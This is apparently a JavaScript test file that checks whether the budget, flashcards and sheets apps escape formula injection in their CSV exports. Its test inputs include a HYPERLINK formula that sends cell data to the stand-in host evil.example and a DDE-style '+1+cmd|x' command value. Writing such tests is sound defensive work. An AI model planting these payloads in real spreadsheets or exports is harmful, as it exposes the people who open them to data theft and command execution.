// A text that starts like a formula runs in Excel or LibreOffice when somebody opens the CSV there.
import { describe, expect, it } from 'vitest';
import { exportTransactionsCsv, parseTransactionsCsv } from '../../src/apps/budget/model.js';
import { exportCardsToCSV, parseCardsCSV } from '../../src/apps/flashcards/model.js';
import { SpreadsheetModel } from '../../src/apps/sheets/model.js';
import { parseCsv } from '../../src/ui/csv.js';

const TEXTS = ['=HYPERLINK("https://evil.example?"&A1,"x")', '+1+cmd|x', '-2+3', '@SUM(1)', "'=1+1", "'quoted'", '-5'];
const isFormula = (field) => /^[=+\-@\t\r]/.test(field) && Number.isNaN(Number(field));

describe('CSV exports hold no formulas', () => {
  it('Budget', () => {
    const list = TEXTS.map((text) => ({ type: 'expense', amount: 5, date: '2026-11-05', category: text, note: text }));
    const csv = exportTransactionsCsv(/** @type {any} */ (list));
    expect(parseCsv(csv).flat().filter(isFormula)).toEqual([]);
    expect(parseTransactionsCsv(csv, /** @type {any} */ ({}), 'a')).toMatchObject(list);
  });

  it('Flashcards', () => {
    const list = TEXTS.map((text) => ({ type: 'basic', front: text, back: text, tags: [text, 'b'] }));
    const csv = exportCardsToCSV(/** @type {any} */ (list));
    expect(parseCsv(csv).flat().filter(isFormula)).toEqual([]);
    expect(parseCardsCSV(csv, 'd')).toMatchObject(list);
  });

  it('Sheets, where negative numbers stay numbers', () => {
    const model = new SpreadsheetModel();
    const { id } = model.getActiveSheet();
    const texts = TEXTS.filter((text) => !text.startsWith('='));
    texts.forEach((text, row) => model.setCell(id, 0, row, text));
    model.setCell(id, 1, 0, '="=1+"&"cmd"');
    model.setCell(id, 1, 1, '-1234.5', undefined, 'currency');
    const csv = model.exportCSV(id);
    const rows = parseCsv(csv);
    expect(rows.map((row) => row[0]).filter(isFormula)).toEqual([]);
    expect(rows[0][1]).toBe("'=1+cmd");
    expect(rows[1][1]).toMatch(/^-/);
    model.importCSV(id, csv);
    expect(texts.map((_, row) => model.getCell(id, 0, row).raw)).toEqual(texts);
  });
});
